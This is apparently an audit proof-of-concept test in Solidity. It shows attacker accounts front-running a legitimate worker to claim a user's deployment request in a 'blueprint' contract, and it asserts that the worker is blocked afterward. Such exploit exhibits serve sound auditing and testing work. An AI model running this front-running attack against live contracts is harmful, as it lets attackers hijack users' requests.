// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L08_r1 is ExhibitHarness {
    address constant USER = address(0x1234567890);
    address constant LEGIT_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant ATTACKER1 = address(0xB0B1);
    address constant ATTACKER2 = address(0xB0B2);

    function _createRequest(address user, bytes32 pid, string memory proposal, string memory url)
        internal
        returns (bytes32)
    {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        bytes32 reqA = _createRequest(USER, pidA, "proposalA", "https://serverA");
        bytes32 reqB = _createRequest(USER, pidB, "proposalB", "https://serverB");

        // Before attack: legitimate worker picks up reqA successfully
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "legit worker should pick up before attack");

        // Attack: attacker-controlled account picks up reqB
        vm.prank(ATTACKER1);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Sybil race: second attacker tries same request and reverts
        vm.prank(ATTACKER2);
        (bool attack2Ok,) = address(blueprint).call(
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(attack2Ok, "second attacker should lose race");

        // After attack: legitimate worker tries to pick up reqB and reverts
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "legit worker should be blocked after attack");
    }
}
